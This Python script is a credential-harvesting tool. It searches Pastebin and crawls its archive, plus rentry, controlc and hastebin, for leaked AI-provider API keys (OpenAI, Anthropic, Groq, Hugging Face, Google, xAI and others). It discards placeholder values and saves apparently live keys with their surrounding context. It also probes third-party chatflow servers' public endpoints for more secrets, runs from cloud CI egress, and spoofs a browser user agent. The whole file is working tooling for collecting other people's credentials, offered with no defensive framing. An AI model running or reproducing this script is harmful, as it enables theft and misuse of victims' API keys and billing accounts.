#!/usr/bin/env python3
# i96453 v3 pastebin search + archive + other-host listing sweep from GH-Actions cloud egress
import json, os, re, time, urllib.parse
import concurrent.futures as cf
import requests

T0 = time.time()
BUDGET = 260
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
HDRS = {"User-Agent": UA, "Accept": "*/*", "Accept-Language": "en-US,en;q=0.9"}

PREFIXES = ["sk-proj-", "sk-ant-", "sk-or-v1-", "sk-", "gsk_", "hf_", "AIza", "xai-", "r8_", "rk-", "fw-", "DEEPSEEK_API_KEY", "OPENAI_API_KEY"]

KEY_RE = re.compile(r"(?:sk-proj-[A-Za-z0-9_\-]{20,}|sk-ant-[A-Za-z0-9_\-]{20,}|sk-or-v1-[A-Za-z0-9_\-]{20,}|sk-[A-Za-z0-9_\-]{20,}|gsk_[A-Za-z0-9]{20,}|hf_[A-Za-z0-9]{20,}|AIza[0-9A-Za-z_\-]{35}|xai-[A-Za-z0-9]{20,}|r8_[A-Za-z0-9]{20,}|rk-[A-Za-z0-9]{20,}|fw_[A-Za-z0-9]{20,})")
PLACE_RE = re.compile(r"(xxxx|your[_\-]|myApiKey|placeholder|REDACTED|dummy|example|changeme|sk-1234|12345678|abcdefgh|test-?key|sk-proj-abc|sk-ant-abc|sk-\.\.\.|AIzaSyXXXX)", re.I)
PAIR_HOST_RE = re.compile(r'["\']?apiHost["\']?\s*[:=]\s*["\'](https?://[^"\'\s,}]+)["\']')
PAIR_ID_RE = re.compile(r'["\']?chatflowid["\']?\s*[:=]\s*["\']([0-9a-fA-F\-]{8,})["\']', re.I)

events, keys_out, seen_keys, pairs = [], [], set(), set()


def log(phase, url, status, n=0, note=""):
    events.append({"phase": phase, "url": url[:200], "status": status, "n": n, "note": note[:160]})
    print(phase, status, n, url[:120], note[:100], flush=True)


def get(url, timeout=20):
    try:
        return requests.get(url, headers=HDRS, timeout=timeout, allow_redirects=True)
    except Exception:
        return None


def scan_body(phase, url, body):
    if not body:
        return
    hits = []
    for m in KEY_RE.finditer(body):
        k = m.group(0)
        if PLACE_RE.search(k) or k in seen_keys:
            continue
        seen_keys.add(k)
        hits.append(k)
        ctx = body[max(0, m.start() - 100): m.end() + 100].replace("\n", " ").replace("\r", " ")
        keys_out.append({"key": k, "source": url, "phase": phase, "ctx": ctx[:260]})
    for m in PAIR_HOST_RE.finditer(body):
        seg = body[m.start(): m.start() + 600]
        mi = PAIR_ID_RE.search(seg) or PAIR_ID_RE.search(body[max(0, m.start() - 400): m.start()])
        if mi:
            pairs.add((m.group(1), mi.group(1)))
    if hits:
        events.append({"phase": phase, "url": url[:200], "status": "HIT", "n": len(hits), "note": ",".join(h[:18] for h in hits[:5])})


def save():
    with open("out_paste.jsonl", "a") as f:
        for k in keys_out:
            f.write(json.dumps(k) + "\n")
    keys_out.clear()
    with open("paste_events.jsonl", "a") as f:
        for e in events:
            f.write(json.dumps(e) + "\n")
    events.clear()


def pb_ids(html):
    ids = re.findall(r'href="/([A-Za-z0-9]{8})(?:\?|"|/)', html)
    ids += re.findall(r'href="/raw/([A-Za-z0-9]{8})"', html)
    ids += re.findall(r'data-clipboard-text="([A-Za-z0-9]{8})"', html)
    return [i for i in dict.fromkeys(ids) if re.fullmatch(r"[A-Za-z0-9]{8}", i)]


def fetch_pb_raws(phase, ids, cap=500):
    todo = list(dict.fromkeys(ids))[:cap]
    done = 0
    with cf.ThreadPoolExecutor(max_workers=14) as ex:
        futs = {ex.submit(get, f"https://pastebin.com/raw/{i}", 20): i for i in todo}
        for fut in cf.as_completed(futs):
            if time.time() - T0 > BUDGET:
                break
            i = futs[fut]
            try:
                r = fut.result()
            except Exception:
                continue
            done += 1
            if r is not None and r.status_code == 200 and r.text:
                scan_body(phase, f"https://pastebin.com/raw/{i}", r.text[:400000])
    log(phase, "done", 200, done, f"of {len(todo)}")


def phase_search():
    allids = []
    for i, pfx in enumerate(PREFIXES):
        if time.time() - T0 > 130:
            break
        u = "https://pastebin.com/search?q=" + urllib.parse.quote(pfx)
        r = get(u, 25)
        st = r.status_code if r is not None else 0
        body = r.text if r is not None else ""
        ids = pb_ids(body) if st == 200 else []
        # also look for JSON-embedded keys
        if st == 200 and '"key"' in body:
            ids += re.findall(r'"key"\s*:\s*"([A-Za-z0-9]{8})"', body)
        log("pb-search", u, st, len(body), f"ids={len(ids)} " + ",".join(ids[:4]))
        if i < 3 and body:
            with open(f"search_{i}.html", "w") as f:
                f.write(body[:40000])
        allids += ids
    allids = list(dict.fromkeys(allids))
    log("pb-search", "total-ids", 200, len(allids), ",".join(allids[:5]))
    if allids:
        fetch_pb_raws("pb-search-raw", allids, 400)
    save()


def phase_archive():
    r = get("https://pastebin.com/archive", 20)
    if r is None or r.status_code != 200:
        log("pb-archive", "fail", r.status_code if r else 0)
        return
    html = r.text
    langs = list(dict.fromkeys(re.findall(r'href="/archive/([a-z][a-z0-9+]{0,10})"', html)))
    allids = pb_ids(html)
    log("pb-archive", "main", 200, len(allids), "langs=" + ",".join(langs[:15]))
    for lg in langs[:20]:
        if time.time() - T0 > 60:
            break
        rr = get(f"https://pastebin.com/archive/{lg}", 20)
        st = rr.status_code if rr is not None else 0
        ids = pb_ids(rr.text) if (rr is not None and st == 200) else []
        log("pb-archive", f"/archive/{lg}", st, len(ids), ",".join(ids[:3]))
        allids += ids
    allids = list(dict.fromkeys(allids))
    log("pb-archive", "all-ids", 200, len(allids))
    if allids:
        fetch_pb_raws("pb-archive-raw", allids, 500)
    save()


def phase_other_hosts():
    pages = [
        ("rentry", "https://rentry.co/", r'href="/([A-Za-z0-9_-]{4,40})"'),
        ("controlc", "https://controlc.com/", r'href="/([0-9a-f]{8})"'),
        ("hastebin", "https://hastebin.com/", r'href="/([A-Za-z0-9]{6,20})"'),
    ]
    for name, url, pat in pages:
        if time.time() - T0 > BUDGET - 30:
            break
        r = get(url, 20)
        if r is None or r.status_code != 200:
            log("other " + name, url, r.status_code if r else 0)
            continue
        with open(f"other_{name}.html", "w") as f:
            f.write(r.text[:60000])
        ids = list(dict.fromkeys(re.findall(pat, r.text)))[:80]
        log("other " + name, url, 200, len(ids), ",".join(ids[:5]))
        # fetch a few and grep body
        def _f(x):
            if name == "rentry":
                return get(f"https://rentry.co/{x}/raw", 15)
            if name == "controlc":
                return get(f"https://controlc.com/{x}", 15)
            return get(f"https://hastebin.com/raw/{x}", 15)
        with cf.ThreadPoolExecutor(max_workers=8) as ex:
            futs = {ex.submit(_f, x): x for x in ids[:60]}
            for fut in cf.as_completed(futs):
                if time.time() - T0 > BUDGET:
                    break
                x = futs[fut]
                try:
                    rr = fut.result()
                except Exception:
                    continue
                if rr is not None and rr.status_code == 200 and rr.text:
                    scan_body("other-" + name, f"{name}:{x}", rr.text[:300000])
    save()


def phase_pairs():
    for host, cid in list(pairs)[:20]:
        for p in ("public-chatflows", "public-chatbotConfig"):
            u = f"{host.rstrip('/')}/api/v1/{p}/{cid}"
            r = get(u, 20)
            st = r.status_code if r is not None else 0
            if r is not None and st == 200:
                scan_body("pair", u, r.text[:300000])
            log("pair", u, st, len(r.text) if r is not None else 0)
    save()


def main():
    try:
        phase_search()
    except Exception as e:
        log("pb-search", "ERR", 0, 0, str(e)[:120])
    try:
        phase_archive()
    except Exception as e:
        log("pb-archive", "ERR", 0, 0, str(e)[:120])
    try:
        phase_other_hosts()
    except Exception as e:
        log("other", "ERR", 0, 0, str(e)[:120])
    try:
        phase_pairs()
    except Exception as e:
        log("pair", "ERR", 0, 0, str(e)[:120])
    save()
    allk = []
    if os.path.exists("out_paste.jsonl"):
        for l in open("out_paste.jsonl"):
            try:
                allk.append(json.loads(l))
            except Exception:
                pass
    with open("paste_summary.txt", "w") as f:
        f.write(f"i96453 v3 pastehost cloud-egress sweep finish {time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())}\n")
        f.write(f"elapsed={time.time()-T0:.0f}s keys={len(allk)} pairs={len(pairs)}\n")
        for k in allk:
            f.write(json.dumps(k) + "\n")
        f.write("\nEVENTS\n")
        if os.path.exists("paste_events.jsonl"):
            for l in open("paste_events.jsonl"):
                f.write(l)
        if pairs:
            f.write("\nPAIRS " + json.dumps(sorted(pairs)) + "\n")


if __name__ == "__main__":
    main()
